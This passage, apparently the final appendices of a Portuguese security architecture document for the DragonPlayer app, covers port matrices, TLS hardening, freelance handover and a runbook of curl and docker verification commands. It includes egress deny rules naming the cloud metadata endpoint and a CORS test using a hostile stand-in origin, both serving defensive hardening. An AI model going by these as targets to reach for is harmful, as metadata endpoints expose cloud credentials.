| **Ingress** | Internet Pública | Reverse Proxy de Borda | `80 / TCP (HTTP)` | Exclusivamente redirecionamento `301` para `HTTPS (443)` | Zero conteúdo ou API servido em HTTP puro |
| **Interno** | Reverse Proxy de Borda | Container DragonPlayer (Rede Bridge Interna) | Porta interna privada / HTTP | Encaminhamento de requisições autenticadas/validadas | Rede Docker isolada (sem exposição direta no host público); `trust proxy` restrito |
| **Egress** | Container DragonPlayer | API Gateway **NixPay** | `443 / TCP (HTTPS)` | Criação de cobranças e consulta/reconciliação de status | Validação estrita de certificado TLS; credenciais decifradas em memória volátil |
| **Egress** | Container DragonPlayer | **Meta Graph API** (`graph.facebook.com`) | `443 / TCP (HTTPS)` | Disparo de mensagens WhatsApp Business Cloud API | Rate limit por minuto/dia + Circuit Breaker + Opt-out atômico pré-envio |
| **Egress** | Container DragonPlayer | **Telegram Bot API** (`api.telegram.org`) | `443 / TCP (HTTPS)` | Campanhas Telegram e alertas críticos de segurança | Token AES-256-GCM + escape Markdown/HTML + respeito ao `retry_after` |
| **Egress** | Container DragonPlayer | Servidor **Evolution API** | `443 / TCP (HTTPS)` | Orquestração de instâncias WhatsApp gerenciadas | API Key AES-256-GCM + isolamento de cadência por instância |
| **Egress** | Container DragonPlayer | Destinos de **Webhooks HTTP** | `443 / TCP (HTTPS)` | Integrações de saída configuradas no `AdminPanel` | Validador anti-SSRF pós-DNS + bloqueio de IPs privados/metadata + timeout estrito |
| **Egress** | Container DragonPlayer (`playwright-core`) | Alvos Web Autorizados | `443 / TCP (HTTPS)` | Automações de navegador em perfis `user-data` isolados | Diretórios isolados por UUID + sem exposição de CDP (`9222`) |
| **Bloqueado** | Internet Pública | Container DragonPlayer / SQLite / CDP | Qualquer outra porta | Proibido por padrão (*Default Deny*) | Zero exposição de banco (SQLite local), zero portas de debug, firewall *default-drop* |

### H.2 Perfil Recomendado de Hardening TLS na Borda

O Reverse Proxy responsável pela terminação TLS à frente do container do DragonPlayer segue o perfil **Mozilla Intermediate/Modern**:

1. **Protocolos Permitidos:** Exclusivamente **TLS 1.3** (preferencial) e **TLS 1.2**; desativação explícita de SSLv3, TLS 1.0 e TLS 1.1.
2. **Suítes Criptográficas (TLS 1.2/1.3):** Apenas cifras **AEAD com Forward Secrecy (ECDHE)** (`TLS_AES_256_GCM_SHA384`, `TLS_CHACHA20_POLY1305_SHA256`, `TLS_AES_128_GCM_SHA256`, `ECDHE-ECDSA/RSA-AES256-GCM-SHA384`), desabilitando RC4, 3DES, CBC legados e cifras anônimas/export.
3. **Gestão de Certificados:** Certificados X.509 com renovação automática (ACME / Let's Encrypt ou CA corporativa), **OCSP Stapling** habilitado e monitoramento de expiração integrado aos alertas operacionais.
4. **Proteção de Webhooks na Borda:** Limite máximo de tamanho de payload (`client_max_body_size`) ajustado por rota (restrito em webhooks/API JSON e dimensionado especificamente na rota autenticada de upload `multer` de 12.000+ leads).

### H.3 Defesa em Profundidade de Saída (*Egress Filtering*)

Além do validador anti-SSRF implementado na camada de aplicação Node.js, recomenda-se manter regras de *Egress Filtering* no firewall do host/rede Docker bloqueando conexões de saída originadas do container DragonPlayer para:
- O endpoint de metadados de nuvem (`169.254.169.254/32` e `fd00:ec2::254/128`);
- Serviços administrativos do host ou de outros containers não relacionados na mesma rede;
- Portas não padronizadas fora de `443/TCP` (HTTPS) e `53/UDP+TCP` (DNS do resolver autorizado).

Essa redundância entre **App-Level SSRF Guard** e **Network-Level Egress Filtering** assegura que mesmo diante de uma eventual falha em uma camada, a movimentação lateral permaneça bloqueada.

---

## Apêndice I — Protocolo de Handover Seguro Freelance, Transição de Custódia & Conformidade de Licenças

Em projetos desenvolvidos sob **Contrato Freelance com NDA** para uma empresa contratante (ecossistema **Dragon Play**), a segurança não se limita ao funcionamento técnico do software em produção: ela também engloba o **encerramento seguro do ciclo de entrega (*Secure Handover*)**, garantindo que a contratante assuma custódia exclusiva de todas as credenciais, que o ambiente do desenvolvedor seja devidamente higienizado e que a cadeia de licenças de terceiros não introduza passivos jurídicos.

### I.1 Artefatos do Pacote de Handover Seguro (*Secure Handover Package*)

No momento da entrega ou transição de fase contratual para a equipe interna da contratante, os seguintes artefatos operacionais são transferidos por canais privados autenticados (jamais por este repositório público de portfólio):

| Artefato de Handover | Conteúdo Operacional (Canal Privado NDA) | Objetivo de Continuidade & Segurança |
| :--- | :--- | :--- |
| **Repositório Privado Íntegro** | Código-fonte completo, lockfile determinístico, Dockerfile endurecido e documentação interna | Garantir independência total da contratante sobre a base de código. |
| **Guia de Bootstrap & Rotação de Chaves** | Procedimento para gerar novas chaves mestras (`MASTER_ENCRYPTION_KEY`, `ADMIN_HMAC_SECRET`) no ambiente de produção da contratante | Assegurar que apenas o ambiente controlado pela contratante detenha as chaves ativas. |
| **Mapa de Integrações Externas** | Lista de credenciais a serem provisionadas no `AdminPanel` (NixPay, Telegram, WhatsApp Cloud API, Evolution API, Webhooks) | Evitar dependência de contas ou tokens de homologação usados durante o desenvolvimento. |
| **Suíte de Testes Negativos & Checklists** | Scripts de verificação automatizada (`NEG-*`) e checklists das Seções 10 e 15 | Permitir que a equipe interna valide continuamente regressões de segurança. |
| **Relatório de Auditoria de Dependências** | Saída limpa de `npm audit` e inventário de licenças permissivas (SBOM) | Comprovar ausência de CVEs críticos e conformidade jurídica de propriedade intelectual. |

### I.2 Protocolo *Zero Lingering Access* (Rotação Pós-Handover)

Como boa prática de segurança em contratos freelance de nível sênior, o protocolo de transição estabelece que **nenhum acesso privilegiado residual** permaneça ativo após a conclusão da entrega ou encerramento da manutenção:

1. **Regeração de Chaves Mestras em Produção:** A contratante gera ou rotaciona `server/data/.secrets.json` diretamente em seu servidor de produção (usando o fluxo da Seção 11.2), garantindo que o desenvolvedor freelance não possua cópia da chave mestra produtiva.
2. **Rotação de Credenciais Administrativas e de Canais:** Senhas do `AdminPanel`, segredo HMAC administrativo, segredos de webhook NixPay e tokens de canais externos utilizados durante testes/implantação assistida são rotacionados pela contratante.
3. **Revogação de Acessos de Infraestrutura:** Chaves SSH temporárias, tokens de registry Docker ou acessos de VPN concedidos durante a fase de deploy são revogados formalmente pela contratante.
4. **Higienização do Ambiente Local do Desenvolvedor:** Quaisquer arquivos temporários de homologação, dumps sintéticos de teste ou credenciais de sandbox são eliminados da estação de desenvolvimento em conformidade com a cláusula de devolução/destruição do NDA.

### I.3 Conformidade de Licenças Open-Source (Higiene Jurídica de IP)

Para proteger a titularidade proprietária do software da empresa contratante (*Dragon Play*), todas as dependências de runtime selecionadas para o DragonPlayer passam por triagem de compatibilidade de licença:

- **Licenças Aprovadas (Permissivas):** `MIT`, `ISC`, `Apache-2.0`, `BSD-2-Clause`, `BSD-3-Clause` — compatíveis com software proprietário fechado sem exigência de abertura de código-fonte (*copyleft*).
- **Licenças Restritas / Evitadas em Runtime Proprietário:** `AGPL-3.0`, `GPL-3.0` e licenças virais incompatíveis com o modelo comercial proprietário do contratante.
- **Módulos Nativos Node.js (`node:crypto`, `node:sqlite`):** Reduzem simultaneamente o risco de vulnerabilidades de cadeia de suprimentos e a exposição jurídica a mudanças inesperadas de licenciamento de bibliotecas terceiras.

### I.4 Quadro-Resumo Executivo para Liderança Técnica e Jurídica

| Pilar de Avaliação | Pergunta-Chave de Recrutadores / Auditores / Jurídico | Resposta Verificável no DragonPlayer |
| :--- | :--- | :--- |
| **Sigilo Contratual (NDA)** | Existe qualquer risco de vazamento de IP, código-fonte, segredos ou PII neste portfólio? | **Não.** Sanitização em 5 estágios + `LICENSE-NDA.md` + zero código/credenciais/PII reais. |
| **Criptografia & Segredos** | Como tokens NixPay, WhatsApp, Telegram, Evolution e sessões Playwright são protegidos? | **AES-256-GCM** (`crypto.ts`) com IV CSPRNG de 12B, `authTag` 16B e chaves em `.secrets.json` (`0600`) fora do webroot. |
| **Controle de Acesso** | Como é garantido o isolamento entre visitantes, clientes (`UserDashboard`) e admins (`AdminPanel`)? | `authMiddleware.ts` com **HMAC-SHA-256** + `timingSafeEqual`, revogação `jti`, filtro `ownerId` anti-IDOR e *fail-closed*. |
| **Integridade Financeira** | É possível forjar pagamentos ou adulterar preços no checkout NixPay? | **Não.** Preço autoritativo no servidor, webhook HMAC sobre `rawBody`, anti-replay (±300s), idempotência SQLite e FSM. |
| **Injeção & Webhooks** | Como SQLi, XSS, CSV Formula Injection e SSRF são neutralizados? | `node:sqlite` parametrizado, `zod` v4, `helmet` v9 (CSP/HSTS), escape CSV (`=+-@\t\r`) e bloqueio SSRF pós-DNS. |
| **Privacidade (LGPD)** | Como o sistema garante respeito estrito a Opt-in e Opt-out em lotes de 12.000+ leads? | Verificação atômica pré-disparo na Lista de Supressão, preservação de Opt-out em reimportações e hash HMAC na eliminação. |
| **Isolamento & Resiliência** | Como sessões `playwright-core`, Docker e APIs externas resistem a falhas e abuso? | `instances/<uuid>/user-data` isolados, Docker não-root (`cap_drop: ALL`), Rate Limiting por canal e Circuit Breaker com pausa automática. |
| **Detecção & Resposta** | Como incidentes são detectados, auditados e contidos rapidamente? | `HistoryTab` estruturada + alertas Telegram sanitizados + Playbook NIST SP 800-61 (Runbooks A–E) + testes negativos `NEG-*`. |

---

## Apêndice J — Guia de Verificação Operacional & Auditoria de Hardening em Produção (Comandos Sanitizados)

Para complementar os checklists das Seções 10 e 15, este apêndice reúne os procedimentos de verificação operacional (*Verification Runbook*) que um engenheiro de segurança ou DevSecOps pode executar contra um ambiente de homologação ou produção do DragonPlayer (substituindo `<HOST_URL>` e `<CONTAINER_NAME>` pelos identificadores privados do ambiente) para comprovar objetivamente que cada controle arquitetural está ativo em runtime.

### J.1 Verificação de Cabeçalhos HTTP (`helmet` v9) & Política de CORS

```bash
# 1. Validar presença de headers defensivos (CSP, HSTS, X-Frame-Options, nosniff) e ausência de X-Powered-By
curl -sSI https://<HOST_URL>/ | grep -iE \
  "strict-transport-security|content-security-policy|x-frame-options|x-content-type-options|referrer-policy|x-powered-by"

# 2. Confirmar que uma origem hostil NÃO recebe Access-Control-Allow-Origin autorizado
curl -sSI -H "Origin: https://evil.invalid" https://<HOST_URL>/api/admin/health \
  | grep -iE "access-control-allow-origin|vary"

# 3. Confirmar que rotas sensíveis nunca permitem cache intermediário
curl -sSI https://<HOST_URL>/api/admin/integrations | grep -i "cache-control"
```

**Critério de Aprovação:**
- `X-Powered-By` ausente;
- `X-Frame-Options: DENY` e `X-Content-Type-Options: nosniff` presentes;
- `Strict-Transport-Security` ativo com `max-age >= 31536000`;
- Origem `https://evil.invalid` rejeitada (ausência de `Access-Control-Allow-Origin: https://evil.invalid` ou `*`);
- Rotas autenticadas retornam `401 Unauthorized` sem token válido e `Cache-Control: no-store`.

### J.2 Verificação de Isolamento de Volumes & Permissões (`.secrets.json` e `node:sqlite`)

```bash
# 1. Confirmar bloqueio absoluto de acesso HTTP ao diretório server/data/
curl -sS -o /dev/null -w "%{http_code}\n" https://<HOST_URL>/server/data/.secrets.json
curl -sS -o /dev/null -w "%{http_code}\n" https://<HOST_URL>/.secrets.json

# 2. Validar permissões POSIX dentro do container (executar no host autorizado)
docker exec <CONTAINER_NAME> stat -c "%a %U:%G %n" \
  /app/server/data \
  /app/server/data/.secrets.json \
  /app/server/data/dragonplayer.sqlite
```

**Critério de Aprovação:**
- Ambas as requisições HTTP retornam `404` ou `403`;
- Diretório `/app/server/data` possui permissão `700` pertencente ao usuário não-root da aplicação;
- `.secrets.json` e o banco SQLite possuem permissão `600` pertencente ao mesmo usuário não-root.

### J.3 Verificação de Hardening do Container Docker

```bash
# 1. Confirmar que o container NÃO executa como root (UID deve ser != 0)
docker exec <CONTAINER_NAME> id

# 2. Inspecionar remoção de Linux capabilities, no-new-privileges e limites de recursos
docker inspect <CONTAINER_NAME> --format \
  "User={{.Config.User}} CapDrop={{.HostConfig.CapDrop}} SecurityOpt={{.HostConfig.SecurityOpt}} Memory={{.HostConfig.Memory}} PidsLimit={{.HostConfig.PidsLimit}} Init={{.HostConfig.Init}}"

# 3. Confirmar que portas de debug (9222 CDP / 9229 Node) NÃO estão publicadas
docker port <CONTAINER_NAME>
```

**Critério de Aprovação:**
- `id` reporta UID/GID não privilegiado (`uid!=0`);
- `CapDrop` contém `ALL`, `SecurityOpt` contém `no-new-privileges:true` e `Init=true`;
- `Memory` e `PidsLimit` definidos explicitamente;
- Nenhuma porta de debug (`9222`, `9229`) ou porta de banco publicada no host.

### J.4 Verificação de Integridade do `node:sqlite` & Processos `playwright-core`

```bash
# 1. Validar integridade estrutural e diretivas defensivas do SQLite (modo leitura/auditoria)
docker exec <CONTAINER_NAME> node -e "
  const { DatabaseSync } = require('node:sqlite');
  const db = new DatabaseSync('/app/server/data/dragonplayer.sqlite', { readOnly: true });
  console.log('integrity:', db.prepare('PRAGMA integrity_check;').all());
  console.log('journal_mode:', db.prepare('PRAGMA journal_mode;').all());
"

# 2. Verificar ausência de processos zombie ou órfãos do Chromium no container
docker exec <CONTAINER_NAME> ps -eo pid,ppid,stat,comm | grep -E "Z|chrom|node"
```

**Critério de Aprovação:**
- `PRAGMA integrity_check` retorna `ok`;
- `journal_mode` confirma `wal`;
- Ausência de processos em estado `Z` (*defunct/zombie*) acumulados no container.

### J.5 Verificação de Cadeia de Suprimentos & Anti-Vazamento em Repositório

```bash
# 1. Auditoria de vulnerabilidades em dependências de produção
npm audit --omit=dev --audit-level=high

# 2. Verificação de ausência de arquivos sensíveis rastreados pelo Git
git ls-files | grep -iE "\.secrets\.json|\.sqlite|\.env($|\.)|user-data"
```

**Critério de Aprovação:**
- Zero vulnerabilidades `HIGH` ou `CRITICAL` exploráveis em dependências de produção;
- Saída vazia no `git ls-files` para qualquer arquivo de segredos, banco SQLite, `.env` ou diretório `user-data`.

### J.6 Síntese da Arquitetura de Defesa em Camadas (*Defense-in-Depth Summary*)

| Camada | Tecnologias / Módulos no DragonPlayer | Papel Defensivo Central |
| :---: | :--- | :--- |
| **Camada 1 — Borda & Rede** | Reverse Proxy HTTPS TLS 1.3 + Firewall *Default-Deny* + *Egress Filtering* | Criptografia em trânsito, HSTS, bloqueio volumétrico e proteção contra movimentação lateral. |
| **Camada 2 — Middleware HTTP** | `helmet` v9 + CORS Allowlist + Rate Limiting + `zod` v4 + `multer` | Hardening de headers, validação schema-first, controle de taxa e upload seguro. |
| **Camada 3 — Identidade & Acesso** | `server/security/authMiddleware.ts` (HMAC-SHA-256 + `timingSafeEqual` + `jti`) | Isolamento entre Público, `UserDashboard` (anti-IDOR) e `AdminPanel`, e validação de webhooks NixPay/captação. |
| **Camada 4 — Criptografia & Dados** | `server/security/crypto.ts` (AES-256-GCM) + `node:sqlite` parametrizado + `.secrets.json` `0600` | Cofre AEAD de credenciais e snapshots, imunidade a SQLi, sanitização CSV e conformidade LGPD (Opt-out atômico). |
| **Camada 5 — Execução & Canais** | `playwright-core` (`instances/<uuid>/user-data`) + Docker não-root + Circuit Breaker | Isolamento cross-instance, contenção de processos, anti-SSRF e resiliência omnichannel. |
| **Camada 6 — Cliente & Observabilidade** | `src/security/` (`e2ee.ts`, `secureStorage.ts`, `securityGuard.ts`) + `HistoryTab` + Telegram | Redução de superfície no browser, auditoria forense e resposta rápida a incidentes (NIST SP 800-61). |

---

*Fim do Documento — **DragonPlayer Security Architecture & NDA Governance** (`docs/SECURITY_AND_NDA.md`).*
*Autor: **Daniel Sobral** | Ecossistema **Dragon Play** — Projeto Freelance sob NDA.*
